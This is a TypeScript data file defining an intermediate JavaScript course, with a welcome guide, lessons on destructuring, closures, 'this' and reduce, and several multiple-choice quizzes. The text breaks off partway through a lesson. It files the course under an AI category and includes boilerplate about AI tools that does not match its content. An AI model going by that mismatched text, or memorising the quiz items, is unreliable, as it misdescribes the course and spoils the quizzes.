import type { Course } from '@/types';
import { DEFAULT_INSTRUCTOR_PROFILE } from '../mockData';

/** JavaScript Level 2: Intermediate Skills. Generated from the course outline; edit the outline and regenerate, or edit here. */
export const JS_LEVEL2_COURSE: Course = {
  id: 'crs_javascript_level2_69',
  instructor_id: 'usr_instructor_001',
  title: 'JavaScript Level 2: Intermediate Skills',
  slug: 'javascript-level-2',
  description: 'Go beyond the basics and write JavaScript the way working developers do. Master destructuring, spread and rest; understand scope, closures and this; process data with reduce, grouping, sorting, Map and Set; format money and dates correctly with Intl; build classes with private fields and know when composition beats inheritance; split code into ES modules and use npm, Vite, ESLint and Prettier; understand the event loop; call APIs like a pro with Promise.all, timeouts, cancelling and retries; write automated tests; speed pages up with debouncing; and protect users from cross-site scripting. You build on the Chop Corner ordering page from JavaScript Fundamentals, ending with a capstone upgrade and a 30-question final test.',
  category: 'Applied AI & Automation',
  track: 'Applied AI & Automation',
  level: 'Intermediate',
  outcome_hook: 'Write organised, tested, fast and safe JavaScript: the step from beginner scripts to real projects.',
  duration_weeks: 5,
  weekly_hours: '3-4 hrs/week',
  skills: [
    'Destructuring, Spread & Rest',
    'Closures, Scope & this',
    'reduce, Map & Set',
    'Classes & Composition',
    'ES Modules & npm',
    'The Event Loop & Promises',
    'Testing JavaScript',
    'Performance & XSS Safety',
  ],
  is_now_open: true,
  is_popular: false,
  cohort_date: 'Rolling Admissions',
  price: 34.99,
  thumbnail_url: '/course-covers/javascript-level-2.svg',
  is_published: true,
  created_at: '2027-01-07T09:00:00Z',
  enrollments_count: 0,
  average_rating: 0,
  reviews_count: 0,
  final_exam_id: 'cbt_javascript_level2_69',
  content_version: 1,
  instructor: DEFAULT_INSTRUCTOR_PROFILE,
  sections: [
    {
      id: 'sec_j2_00',
      course_id: 'crs_javascript_level2_69',
      title: 'Getting started',
      position: 1,
      lessons: [
        {
          id: 'les_j2_00_00',
          section_id: 'sec_j2_00',
          title: 'Start here: welcome and course guide',
          type: 'article',
          summary: 'How the course works, the Chop Corner version 2 project, what you need, quizzes and the final test.',
          implementation_tip: 'Revise any Level 1 topic that feels shaky first.',
          content: `### Welcome to JavaScript Level 2

In [JavaScript Fundamentals](/courses/javascript-fundamentals) you learned the essentials: variables, decisions, loops, functions, arrays, objects, JSON, the DOM, events, and fetching data with async/await. With that, you built Chop Corner's first ordering page. **Level 2** is about writing JavaScript the way professional teams do: **organised** into modules, **predictable** because you understand how the language really works, **tested**, **fast** and **safe**.

![From Level 1 to Level 2: one long script becomes modules; copying objects becomes deliberate copying with spread and structuredClone; trying things until they work becomes understanding closures, this and the event loop; and checking by hand becomes automated tests.](/lesson-images/javascript-level-2/level-1-to-2.svg)

#### 1. What you'll be able to do by the end

- Write modern, compact code with **destructuring**, **spread**, **rest** and **default parameters**, and copy data safely.
- Explain **scope**, **closures** and **this**, and fix the bugs they cause.
- Process data with **reduce**, **Object.groupBy**, sorting comparators, **Map** and **Set**.
- Format money and dates correctly with **Intl**, and avoid floating-point money bugs.
- Build **classes** with private fields and getters, and choose **composition** over inheritance where it fits.
- Split code into **ES modules**, and use **npm**, **Vite**, **ESLint** and **Prettier**.
- Predict the order async code runs in, using the **event loop**.
- Call APIs robustly with **Promise.all**, **timeouts**, **cancelling** and **retries**.
- Write automated **tests** with Node's built-in test runner.
- Make pages faster with **debouncing**, and protect users from **cross-site scripting**.

#### 2. The course at a glance

| | |
|---|---|
| **Level** | Intermediate. JavaScript Fundamentals or the same basics |
| **Length** | About 17 hours: 5 weeks at about 3 to 4 hours a week |
| **Start date** | Rolling admissions: start whenever you like and go at your own pace |
| **Modules** | Getting started, then 7 modules |
| **Lessons** | This guide, a starting quiz, 14 reading lessons (including a capstone) and 6 module quizzes |
| **Final test** | 30 questions, 45 minutes, 70% to pass (at least 21 correct) |

#### How this course stays up to date

AI tools change every few weeks: new apps launch, features are renamed, prices move and some tools disappear. So this course is written in two layers:

- **Skills that last.** How to plan the work, give clear instructions, check the results, protect people's privacy and stay honest with the people you work for. These don't change when an app does, and they are what the quizzes and the final test are about.
- **Details that change.** Tool names, features, plan limits and rules. You'll find these in boxes marked **Changes often**, each with the date we last checked it and a link to the official page. **When a tool or rule and a lesson disagree, the official page wins.**

The course never quotes prices for tools: they change too often. Follow the official link when you need one.

#### How the course works

The course is **self-paced and fully online**. Every reading lesson has the same layout: a short summary, the main lesson, a **Your turn** activity, and links to official pages. Below each lesson you'll find tabs for **Notes** (key points and "Words to know"), **your own study notes**, and **Q&A**.

When you finish a reading lesson, click **Mark complete**. Quizzes are marked complete automatically when you pass.

**What you should know first.** You should be comfortable with \`const\` and \`let\`, if/else, loops, functions and arrow functions, arrays with \`map\` and \`filter\`, objects, JSON, selecting and changing page elements, events, and \`fetch\` with \`async\`/\`await\`, as taught in [JavaScript Fundamentals](/courses/javascript-fundamentals). If any feel shaky, revise them first.

**A running example.** You'll continue with *Tolu*, the trainee developer at **Chop Corner**, a small restaurant in Ibadan. The first ordering page works, and it's popular. Now the owner, *Mrs Adeyemi*, wants more: a search box, menu categories, opening hours, a basket that's never wrong, and fewer "the page froze" complaints. Tolu's job in this course is to turn a beginner's script into a small, solid app.

The menu you'll use (prices in naira, ₦):

| Dish | Price | Category |
|---|---|---|
| Jollof rice | 1,500 | Mains |
| Fried rice | 1,600 | Mains |
| Chicken | 2,000 | Mains |
| Dodo | 500 | Sides |
| Moi moi | 700 | Sides |
| Zobo | 400 | Drinks |
| Chapman | 900 | Drinks |

The basket rules from Level 1 still apply: **delivery is ₦800, and free for orders of ₦10,000 or more.**

#### 3. Module by module

| Module | What you'll learn | Time |
|---|---|---|
| **Getting started** | This guide and a starting quiz | About 20 minutes |
| **1. Modern JavaScript, properly** | Destructuring, spread, rest and copying; scope, closures and this | About 2 hours 30 minutes |
| **2. Working with data** | reduce, grouping and sorting; Map, Set, money and dates | About 2 hours 30 minutes |
| **3. Objects and classes** | Classes and private fields; prototypes, inheritance and composition | About 2 hours 30 minutes |
| **4. Modules and tools** | ES modules; npm, Vite, ESLint and Prettier | About 2 hours 30 minutes |
| **5. Async in depth** | The event loop; Promise.all, timeouts, cancelling and retries | About 2 hours 30 minutes |
| **6. Quality and safety** | Automated tests; performance, security and AI | About 2 hours 30 minutes |
| **7. Capstone and final test** | Chop Corner ordering app, version 2, then revision | About 3 hours |

#### 4. A suggested study plan

| Week | Study and practice | About |
|---|---|---|
| **Week 1** | This guide, the starting quiz, Modules 1 and 2 | 4 hours |
| **Week 2** | Module 3 | 3 hours |
| **Week 3** | Modules 4 and 5 | 4 hours |
| **Week 4** | Module 6 | 3 hours |
| **Week 5** | The capstone, revision and the final test | 3 hours |

#### Quizzes and the final test

**The starting quiz** is not graded. It shows you what you already know. Choose "I'm not sure" whenever you don't know an answer, rather than guessing.

**Module quizzes** come at the end of Modules 1 to 6. Each has **5 questions**, and you need **4 out of 5 (70%)** to pass. You'll see an explanation after each answer, and you can retake a quiz as often as you like.

**The final test** comes after Module 7: **30 questions in 45 minutes**, with a timer that submits automatically when time runs out. You can move between questions and flag any to come back to. You need **70%, which is at least 21 out of 30**, to pass. The test is about the lasting skills in the course, not about where a button is in one app.

#### What you need to do to pass

1. **Complete every lesson**, marking each reading lesson complete.
2. **Pass all six module quizzes** with at least 70%.
3. **Pass the final test** with at least 70%.

When every lesson is complete, your **certificate of completion** appears on your dashboard.

#### 5. What you'll need

- **For Modules 1 to 3:** the **ReactJav IDE Sandbox** (sign in, open the menu, choose **Intranet**, then **IDE Sandbox**, and pick **JavaScript**) or your browser's console. Every example runs there.
- **From Module 4:** **Node.js** (the free LTS version from nodejs.org) and a code editor such as **Visual Studio Code** (free). Module 4 walks you through installing both.
- **A computer.** Phones are fine for reading, but you need a keyboard to code.

> **Free route:** Everything in this course is free: the ReactJav IDE Sandbox, Node.js, Visual Studio Code, npm packages used in the lessons, and the documentation linked in each lesson.

#### 6. Related ReactJav courses

- [JavaScript Fundamentals](/courses/javascript-fundamentals): Level 1, if you need a refresher.
- [React for Beginners](/courses/react-for-beginners): the most popular way to build interfaces with JavaScript.
- [Backend Basics: APIs and Databases with Node.js](/courses/backend-basics-nodejs): JavaScript on the server.
- [Git, GitHub and Teamwork](/courses/git-github-and-teamwork): save and share your code properly.

#### Getting help

- **Questions about a lesson:** use the **Q&A** tab under the lesson.
- **Problems with a tool** (an account, billing, a bug): use that tool's official help centre, linked in the lessons.
- **Problems with your ReactJav account, access or payment:** use our **Contact** page.

**A note on privacy:** never paste passwords, bank details, or other people's private information into an AI tool or into a lesson's Q&A.

You're ready to begin. Start with the **starting quiz**.`,
          lecture_notes: `#### Key points
- Level 2 is about organised, predictable, tested, fast and safe JavaScript.
- You need the Level 1 skills: functions, arrays, objects, the DOM, events and fetch with async/await.
- The running example is Tolu upgrading Chop Corner's ordering page, with the same menu and delivery rules.
- Modules 1 to 3 run in the IDE Sandbox or browser console; from Module 4 you use Node.js and a code editor, both free.

#### Words to know
- **Module:** a file of code that shares chosen parts with other files.
- **Test:** code that checks other code gives the right answers.
- **Toolchain:** the set of tools developers use to build, check and run code.`,
          duration_seconds: 720,
          position: 1,
          is_free_preview: true,
          is_completed: false,
        },
        {
          id: 'les_j2_00_01',
          section_id: 'sec_j2_00',
          title: 'Starting quiz: what do you already know?',
          type: 'quiz',
          summary: 'A short, ungraded quiz to show what you already know. Choose “I’m not sure” if you don’t know.',
          duration_seconds: 480,
          position: 2,
          is_free_preview: true,
          is_completed: false,
          quiz_questions: [
            {
              id: 'q_j2_pre_1',
              lesson_id: 'les_j2_00_01',
              question: 'What does const { name, price } = dish; do?',
              options: [
                'Deletes the name and price properties from the dish object',
                'Creates a brand-new dish object containing only two properties',
                'Freezes dish so its name and price can never be changed',
                'Copies dish.name and dish.price into two new variables',
                'I’m not sure',
              ],
              position: 1,
            },
            {
              id: 'q_j2_pre_2',
              lesson_id: 'les_j2_00_01',
              question: 'What is a closure in JavaScript?',
              options: [
                'An object with no properties that is used to end a block of code',
                'A way of closing the browser tab once a script has completed',
                'A function that has finished running and released all of its variables',
                'A function that remembers variables from where it was created',
                'I’m not sure',
              ],
              position: 2,
            },
            {
              id: 'q_j2_pre_3',
              lesson_id: 'les_j2_00_01',
              question: 'What does [1, 2, 3].reduce((sum, n) => sum + n, 0) return?',
              options: [
                '6',
                '3',
                '[1, 2, 3]',
                '0',
                'I’m not sure',
              ],
              position: 3,
            },
            {
              id: 'q_j2_pre_4',
              lesson_id: 'les_j2_00_01',
              question: 'What is a Set useful for?',
              options: [
                'Running pieces of code later, on a timer',
                'Sorting numbers from smallest to largest',
                'Keeping only unique values',
                'Storing passwords safely in the browser',
                'I’m not sure',
              ],
              position: 4,
            },
            {
              id: 'q_j2_pre_5',
              lesson_id: 'les_j2_00_01',
              question: 'In a class, what does a field starting with # mean?',
              options: [
                'It is shared automatically with every page on the website',
                'It is private and cannot be read from outside the class',
                'It is a comment that JavaScript ignores when the class runs',
                'It is a number field that only accepts whole-number values',
                'I’m not sure',
              ],
              position: 5,
            },
            {
              id: 'q_j2_pre_6',
              lesson_id: 'les_j2_00_01',
              question: 'What does import { total } from \'./basket.js\' do?',
              options: [
                'Uses the total function exported by another file',
                'Downloads basket.js from the internet every time it runs',
                'Copies the whole of basket.js into the page as plain text',
                'Deletes the total function from basket.js after reading it',
                'I’m not sure',
              ],
              position: 6,
            },
            {
              id: 'q_j2_pre_7',
              lesson_id: 'les_j2_00_01',
              question: 'Which runs first: a setTimeout of 0 ms or an already-resolved promise’s .then?',
              options: [
                'They run at exactly the same time',
                'The promise’s .then',
                'Neither ever runs',
                'The setTimeout',
                'I’m not sure',
              ],
              position: 7,
            },
            {
              id: 'q_j2_pre_8',
              lesson_id: 'les_j2_00_01',
              question: 'Why is el.innerHTML = userInput dangerous?',
              options: [
                'It only works in old browsers and fails in modern ones',
                'It makes the whole page load much more slowly than usual',
                'The input could contain code that runs in the page',
                'It deletes the element and every element inside it too',
                'I’m not sure',
              ],
              position: 8,
            },
          ],
        },
      ],
    },
    {
      id: 'sec_j2_01',
      course_id: 'crs_javascript_level2_69',
      title: 'Module 1: Modern JavaScript, properly',
      position: 2,
      lessons: [
        {
          id: 'les_j2_01_01',
          section_id: 'sec_j2_01',
          title: '1.1 Destructuring, spread, rest and safe copying',
          type: 'article',
          summary: 'Unpacking objects and arrays, spread and rest, default parameters, shallow and deep copies.',
          implementation_tip: 'Spread copies are shallow; use structuredClone for nested data.',
          content: `### Destructuring, spread, rest and safe copying

Modern JavaScript has short, readable ways to unpack values, combine them and copy them. You'll see them in almost every codebase, including React. This lesson covers them properly, including the copying mistakes that cause some of the most confusing bugs.

#### 1. Destructuring objects

Instead of reading properties one by one:

\`\`\`js
const dish = { name: 'Jollof rice', price: 1500, category: 'Mains' };

const { name, price } = dish;
console.log(name, price); // → Jollof rice 1500

const { category: type, spicy = false } = dish;
console.log(type, spicy); // → Mains false
\`\`\`

- \`{ name, price }\` creates variables with the **same names** as the properties.
- \`category: type\` **renames**: it reads \`dish.category\` into a variable called \`type\`.
- \`spicy = false\` gives a **default** when the property is missing (\`undefined\`).

Destructuring in **function parameters** is very common. The function says exactly which properties it uses:

\`\`\`js
function label({ name, price }) {
  return \`\${name}: ₦\${price}\`;
}
console.log(label({ name: 'Zobo', price: 400 })); // → Zobo: ₦400
\`\`\`

#### 2. Destructuring arrays

Array destructuring goes **by position**:

\`\`\`js
const [first, second, ...others] = ['Jollof rice', 'Fried rice', 'Chicken', 'Dodo'];
console.log(first);  // → Jollof rice
console.log(others); // → ['Chicken', 'Dodo']

let a = 1;
let b = 2;
[a, b] = [b, a]; // swap without a temporary variable
console.log(a, b); // → 2 1
\`\`\`

![Destructuring as unpacking a box: the dish object holds name, price and category; const name, price takes out two values into their own variables, leaving the object unchanged.](/lesson-images/javascript-level-2/destructure.svg)

#### 3. Spread: \`...\` to expand

**Spread** expands an array or object into the place where it's written:

\`\`\`js
const mains = ['Jollof rice', 'Fried rice'];
const sides = ['Dodo', 'Moi moi'];
const all = [...mains, ...sides, 'Zobo'];
console.log(all.length); // → 5

const prices = [1500, 1600, 500];
console.log(Math.max(...prices)); // → 1600

const base = { name: 'Jollof rice', price: 1500 };
const special = { ...base, price: 1350, onOffer: true };
console.log(special); // → { name: 'Jollof rice', price: 1350, onOffer: true }
\`\`\`

With objects, **later properties win**: \`price: 1350\` replaces the price copied from \`base\`. That's how you make an updated copy without changing the original, a pattern React uses constantly.

#### 4. Rest: \`...\` to collect

The same three dots, on the **receiving** side, collect "the rest":

\`\`\`js
function orderTotal(deliveryFee, ...prices) {
  return prices.reduce((sum, p) => sum + p, 0) + deliveryFee;
}
console.log(orderTotal(800, 1500, 400, 500)); // → 3200

const { price, ...withoutPrice } = { name: 'Dodo', price: 500, category: 'Sides' };
console.log(withoutPrice); // → { name: 'Dodo', category: 'Sides' }
\`\`\`

How to tell them apart: **spread** is used where values are *given* (in an array, an object or a function call); **rest** is used where values are *received* (in parameters or on the left of \`=\`).

#### 5. Default parameters

\`\`\`js
function deliveryFee(subtotal, freeFrom = 10000, fee = 800) {
  return subtotal >= freeFrom ? 0 : fee;
}
console.log(deliveryFee(9500));  // → 800
console.log(deliveryFee(12000)); // → 0
\`\`\`

A default is used only when the argument is \`undefined\` (missing). Passing \`null\` or \`0\` does **not** trigger it.

#### 6. Copying: shallow versus deep

Objects and arrays are stored **by reference**. \`const b = a\` doesn't copy anything; both names point at the same object. Spread makes a **shallow copy**: a new outer object, but nested objects are still shared.

\`\`\`js
const order = { id: 1, items: [{ name: 'Zobo', qty: 1 }] };

const shallow = { ...order };
shallow.items[0].qty = 5;
console.log(order.items[0].qty); // → 5

const deep = structuredClone(order);
deep.items[0].qty = 9;
console.log(order.items[0].qty); // → 5
\`\`\`

![Shallow versus deep copy: a shallow copy with spread creates a new outer object but both copies still point to the same items array; structuredClone creates a completely separate copy of everything.](/lesson-images/javascript-level-2/shallow-deep.svg)

Changing the shallow copy's item changed the original, because both share the same \`items\` array. \`structuredClone\` (in all modern browsers and Node 17+) copies everything, nested parts included. It can't copy functions or DOM elements; for plain data it's ideal.

**Freezing.** \`Object.freeze(obj)\` stops changes to an object's own properties, which is useful for constants like a price list. It's also shallow: nested objects can still change.

#### 7. Tolu's improvement

Tolu's Level 1 basket changed quantities directly, which caused a bug: the "order summary" panel showed the *new* quantity for an old order. The fix: never change the basket in place; make an updated copy instead.

\`\`\`js
const basket = [{ name: 'Jollof rice', price: 1500, qty: 1 }];

function addOne(items, name) {
  return items.map((it) => (it.name === name ? { ...it, qty: it.qty + 1 } : it));
}

const updated = addOne(basket, 'Jollof rice');
console.log(basket[0].qty, updated[0].qty); // → 1 2
\`\`\`

#### 8. Your turn

1. Write \`describe({ name, price, category = 'Other' })\` that returns \`'Chapman (Drinks): ₦900'\`, and test it with an object that has no category.
2. Use rest to write \`cheapest(...prices)\` that returns the smallest price.
3. Make a deep copy of an order with \`structuredClone\`, change a nested quantity, and show the original is unchanged.

#### 9. Learn more

- [MDN: destructuring](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Operators/Destructuring)
- [MDN: spread syntax](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Operators/Spread_syntax)
- [MDN: rest parameters](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Functions/rest_parameters)
- [MDN: default parameters](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Functions/Default_parameters)
- [MDN: structuredClone()](https://developer.mozilla.org/en-US/docs/Web/API/Window/structuredClone)
- [MDN: Object.freeze()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Object/freeze)`,
          lecture_notes: `#### Key points
- Destructuring unpacks properties or array items into variables, with renaming and defaults.
- Spread (...) expands values where they are given; rest (...) collects them where they are received.
- In object spread, later properties win: { ...base, price: 1350 } makes an updated copy.
- Defaults apply only to undefined, not null or 0.
- Spread copies are shallow; use structuredClone for a deep copy of plain data.

#### Words to know
- **Destructuring:** unpacking values from objects or arrays into variables.
- **Shallow copy:** a new outer object whose nested parts are still shared.
- **Reference:** a pointer to where an object is stored; copying a reference doesn't copy the object.`,
          duration_seconds: 2400,
          position: 1,
          is_free_preview: true,
          is_completed: false,
        },
        {
          id: 'les_j2_01_02',
          section_id: 'sec_j2_01',
          title: '1.2 Scope, closures and this',
          type: 'article',
          summary: 'Block scope, closures for private state, once and memoise, and how this is decided.',
          implementation_tip: 'Methods are normal functions; callbacks inside them are arrows.',
          content: `### Scope, closures and \`this\`

Three ideas explain most of JavaScript's "why did that happen?" moments: **scope** (where a variable can be seen), **closures** (functions that remember) and **\`this\`** (which object a function is working on). Once you understand them, many bugs become obvious.

#### 1. Scope

A variable declared with \`let\` or \`const\` exists only inside the **block** \`{ }\` where it's declared, and inner blocks can see outer variables, not the other way round.

\`\`\`js
const shop = 'Chop Corner';
function greet() {
  const message = \`Welcome to \${shop}\`;
  return message;
}
console.log(greet()); // → Welcome to Chop Corner
console.log(typeof message); // → undefined
\`\`\`

\`greet\` can see \`shop\` (outer), but code outside can't see \`message\` (inner). That's called **lexical scope**: what a function can see depends on *where it's written*.

**Hoisting and the temporal dead zone.** Function declarations can be called before the line they're written on. \`let\` and \`const\` variables can't be used before their line: you get a \`ReferenceError\`. The old \`var\` keyword ignores blocks and gives \`undefined\` instead of an error, which hides bugs, so modern code uses \`const\` and \`let\` only.

#### 2. Closures: functions that remember

When a function is created inside another, it keeps access to the outer function's variables **even after the outer function has finished**. That's a **closure**.

\`\`\`js
function makeOrderNumbers(prefix) {
  let next = 1;
  return function () {
    const id = \`\${prefix}-\${next}\`;
    next = next + 1;
    return id;
  };
}

const nextIbadan = makeOrderNumbers('IB');
console.log(nextIbadan()); // → IB-1
console.log(nextIbadan()); // → IB-2
const nextOyo = makeOrderNumbers('OY');
console.log(nextOyo());    // → OY-1
\`\`\`

![A closure as a backpack: makeOrderNumbers finishes, but the function it returns carries a backpack holding prefix and next, so each call can read and update them. A second call to makeOrderNumbers makes a separate backpack.](/lesson-images/javascript-level-2/closure.svg)

Each call to \`makeOrderNumbers\` creates a fresh \`next\`. Nothing outside can change it: closures give you **private state**.

#### 3. Useful closure patterns

**Run only once** (for example, sending an order a single time even if the button is double-clicked):

\`\`\`js
function once(fn) {
  let done = false;
  return (...args) => {
    if (done) return undefined;
    done = true;
    return fn(...args);
  };
}

const sendOrder = once(() => 'Order sent');
console.log(sendOrder()); // → Order sent
console.log(sendOrder()); // → undefined
\`\`\`

**Remembering results** (memoising) so slow calculations run once per input:

\`\`\`js
function memoise(fn) {
  const cache = new Map();
  return (n) => {
    if (!cache.has(n)) cache.set(n, fn(n));
    return cache.get(n);
  };
}

let calls = 0;
const slowSquare = (n) => { calls++; return n * n; };
const fastSquare = memoise(slowSquare);
fastSquare(12); fastSquare(12); fastSquare(12);
console.log(calls); // → 1
\`\`\`

You'll use closures again for **debouncing** in Module 6, and React's hooks are built on them.

#### 4. \`this\`: depends on how a function is called

\`this\` is decided by **how** a normal function is called, not where it's written:

| Call | \`this\` is |
|---|---|
| \`basket.total()\` (a method call) | \`basket\`, the object before the dot |
| \`total()\` (a plain call) | \`undefined\` in strict mode and modules |
| An arrow function | Whatever \`this\` was where the arrow was written |
| \`total.bind(basket)\` | Always \`basket\` |

\`\`\`js
const basket = {
  items: [1500, 400],
  total() {
    return this.items.reduce((s, p) => s + p, 0);
  },
};
console.log(basket.total()); // → 1900

const loose = basket.total;
try {
  loose();
} catch (e) {
  console.log(e.constructor.name); // → TypeError
}

const fixed = basket.total.bind(basket);
console.log(fixed()); // → 1900
\`\`\`

Copying the method into \`loose\` loses the object before the dot, so \`this\` is \`undefined\` and reading \`this.items\` throws. This happens all the time with event listeners and callbacks: \`button.addEventListener('click', basket.total)\` loses \`this\` the same way. Fixes: \`bind\`, or wrap it in an arrow function: \`() => basket.total()\`.

#### 5. Arrow functions and \`this\`

Arrow functions **don't have their own \`this\`**; they use the \`this\` of the code around them. That makes them perfect *inside* methods, and wrong *as* methods:

\`\`\`js
const shop = {
  name: 'Chop Corner',
  dishes: ['Jollof rice', 'Zobo'],
  list() {
    return this.dishes.map((d) => \`\${this.name}: \${d}\`);
  },
};
console.log(shop.list()); // → ['Chop Corner: Jollof rice', 'Chop Corner: Zobo']
\`\`\`

The arrow inside \`map\` uses \`list\`'s \`this\`, which is \`shop\`. Had \`list\` itself been an arrow function, \`this\` would not be \`shop\`. Rule of thumb: **methods are normal functions; callbacks inside them are arrows.**

![Four ways a function can be called and what this becomes: a method call uses the object before the dot; a plain call gives undefined; an arrow function borrows this from outside; bind fixes this to a chosen object.](/lesson-images/javascript-level-2/this-rules.svg)

#### 6. Your turn

1. Write \`makeCounter()\` that returns an object with \`add()\` and \`value()\` methods sharing a private count.
2. Use \`once\` so a "Place order" handler can only run once, and test it by calling it three times.
3. Explain, in a comment, why \`setTimeout(basket.total, 100)\` loses \`this\`, and fix it two ways.

#### 7. Learn more

- [MDN: closures](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Closures)
- [javascript.info: variable scope and closures](https://javascript.info/closure)
- [MDN: this](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Operators/this)
- [MDN: Function.prototype.bind()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Function/bind)
- [MDN: hoisting](https://developer.mozilla.org/en-US/docs/Glossary/Hoisting)`,
          lecture_notes: `#### Key points
- let and const are block-scoped; inner code sees outer variables, not the reverse.
- A closure is a function that keeps access to the variables around where it was created, giving private state.
- Closure patterns: counters, once, memoise, and later debounce.
- this depends on how a normal function is called; copying a method loses its object.
- Arrow functions borrow this from outside: use them for callbacks inside methods, not as methods.

#### Words to know
- **Scope:** the part of the code where a variable can be used.
- **Closure:** a function together with the variables it remembers.
- **Memoise:** store results so a function doesn't repeat the same work.`,
          duration_seconds: 2700,
          position: 2,
          is_free_preview: true,
          is_completed: false,
        },
        {
          id: 'les_j2_01_03',
          section_id: 'sec_j2_01',
          title: '1.3 Module 1 quiz',
          type: 'quiz',
          summary: 'Check your understanding of modern syntax, closures and this.',
          duration_seconds: 420,
          position: 3,
          is_free_preview: false,
          is_completed: false,
          quiz_questions: [
            {
              id: 'q_j2_01',
              lesson_id: 'les_j2_01_03',
              question: 'What does const { category: type } = dish; create?',
              options: [
                'A variable called type holding dish.category',
                'A variable called category holding the value of type',
                'A new property called type, added to the dish object',
                'An error, because renaming while destructuring is not allowed',
              ],
              position: 1,
            },
            {
              id: 'q_j2_02',
              lesson_id: 'les_j2_01_03',
              question: 'What does { ...base, price: 1350 } produce?',
              options: [
                'base itself, with its original price changed to 1350',
                'A copy of base with price replaced by 1350',
                'An error, because spread cannot be mixed with new values',
                'An array containing the base object followed by 1350',
              ],
              position: 2,
            },
            {
              id: 'q_j2_03',
              lesson_id: 'les_j2_01_03',
              question: 'In function total(fee, ...prices), what is prices?',
              options: [
                'A copy of the fee value, stored as a number',
                'Always undefined, because rest needs a default',
                'An array of all the arguments after the first',
                'Only the first price passed in after the fee',
              ],
              position: 3,
            },
            {
              id: 'q_j2_04',
              lesson_id: 'les_j2_01_03',
              question: 'function f(x = 5) {} — when is the default 5 used?',
              options: [
                'Whenever x is 0 or an empty string',
                'Whenever x is null or not a number',
                'When x is undefined or missing',
                'Every single time that f is called',
              ],
              position: 4,
            },
            {
              id: 'q_j2_05',
              lesson_id: 'les_j2_01_03',
              question: 'After const copy = { ...order }; copy.items[0].qty = 5; what happens to order.items[0].qty?',
              options: [
                'It also becomes 5, because spread is a shallow copy',
                'It becomes undefined, because the items were moved to copy',
                'An error is thrown, because copies cannot be changed at all',
                'It stays the same, because spread always makes a deep copy',
              ],
              position: 5,
            },
            {
              id: 'q_j2_06',
              lesson_id: 'les_j2_01_03',
              question: 'What is a closure?',
              options: [
                'A way of closing the browser tab once a script has fully completed its work',
                'A block of code with no variables that is used to end a script early',
                'A function that has stopped running and released all of its variables',
                'A function that keeps access to variables from where it was created',
              ],
              position: 6,
            },
            {
              id: 'q_j2_07',
              lesson_id: 'les_j2_01_03',
              question: 'const loose = basket.total; loose(); — why does this.items fail?',
              options: [
                'basket.total was deleted from basket when it was copied into loose',
                'loose is a full copy of basket, so items now belongs to loose instead',
                'Arrow functions cannot read items, and every method is an arrow here',
                'The call has no object before the dot, so this is undefined',
              ],
              position: 7,
            },
            {
              id: 'q_j2_08',
              lesson_id: 'les_j2_01_03',
              question: 'Why use an arrow function as the callback inside a method’s map?',
              options: [
                'It makes this undefined, which keeps the method safer',
                'It uses the method’s this instead of its own',
                'Arrow functions always run faster than normal functions',
                'The map method only accepts arrow functions as callbacks',
              ],
              position: 8,
            },
          ],
        },
      ],
    },
    {
      id: 'sec_j2_02',
      course_id: 'crs_javascript_level2_69',
      title: 'Module 2: Working with data',
      position: 3,
      lessons: [
        {
          id: 'les_j2_02_01',
          section_id: 'sec_j2_02',
          title: '2.1 reduce, grouping, sorting and data pipelines',
          type: 'article',
          summary: 'reduce with an accumulator, Object.groupBy, comparators and toSorted, find, some, every and pipelines.',
          implementation_tip: 'Always give reduce a starting value.',
          content: `### reduce, grouping, sorting and data pipelines

Level 1 used \`map\` and \`filter\`. Real data work needs more: totals, groups, counts, rankings and searches. This lesson covers \`reduce\`, \`Object.groupBy\`, sorting properly, and chaining steps into readable **pipelines**.

All examples use this menu:

\`\`\`js
const menu = [
  { name: 'Jollof rice', price: 1500, category: 'Mains' },
  { name: 'Fried rice', price: 1600, category: 'Mains' },
  { name: 'Chicken', price: 2000, category: 'Mains' },
  { name: 'Dodo', price: 500, category: 'Sides' },
  { name: 'Moi moi', price: 700, category: 'Sides' },
  { name: 'Zobo', price: 400, category: 'Drinks' },
  { name: 'Chapman', price: 900, category: 'Drinks' },
];
console.log(menu.length); // → 7
\`\`\`

#### 1. reduce: turning many values into one

\`reduce\` walks through an array carrying an **accumulator**: a running result that each item updates.

\`\`\`js
const menu = [
  { name: 'Jollof rice', price: 1500, category: 'Mains' },
  { name: 'Fried rice', price: 1600, category: 'Mains' },
  { name: 'Chicken', price: 2000, category: 'Mains' },
  { name: 'Dodo', price: 500, category: 'Sides' },
  { name: 'Moi moi', price: 700, category: 'Sides' },
  { name: 'Zobo', price: 400, category: 'Drinks' },
  { name: 'Chapman', price: 900, category: 'Drinks' },
];
const basket = [
  { name: 'Jollof rice', price: 1500, qty: 2 },
  { name: 'Zobo', price: 400, qty: 3 },
];
const subtotal = basket.reduce((sum, item) => sum + item.price * item.qty, 0);
console.log(subtotal); // → 4200
\`\`\`

![reduce step by step: the accumulator starts at 0; adding Jollof rice, 2 at ₦1,500, makes 3,000; adding Zobo, 3 at ₦400, makes 4,200, the final result.](/lesson-images/javascript-level-2/reduce.svg)

- The callback gets \`(accumulator, item)\` and **returns the new accumulator**.
- The second argument (\`0\`) is the **starting value**. Always give one: without it, \`reduce\` starts with the first item, which breaks on empty arrays and when items are objects.

The accumulator can be anything, such as an object of counts:

\`\`\`js
const orders = ['Jollof rice', 'Zobo', 'Jollof rice', 'Dodo', 'Zobo', 'Jollof rice'];
const counts = orders.reduce((acc, dish) => {
  acc[dish] = (acc[dish] ?? 0) + 1;
  return acc;
}, {});
console.log(counts); // → { 'Jollof rice': 3, Zobo: 2, Dodo: 1 }
\`\`\`

\`reduce\` can do anything a loop can, but it isn't always the clearest choice. For "add these up" and "count these", it's ideal. For complicated logic, a plain \`for...of\` loop is often easier to read, and that's fine.

#### 2. Grouping with Object.groupBy

Grouping is so common that JavaScript now has it built in (all modern browsers, and Node 21+):

\`\`\`js
const menu = [
  { name: 'Jollof rice', price: 1500, category: 'Mains' },
  { name: 'Fried rice', price: 1600, category: 'Mains' },
  { name: 'Chicken', price: 2000, category: 'Mains' },
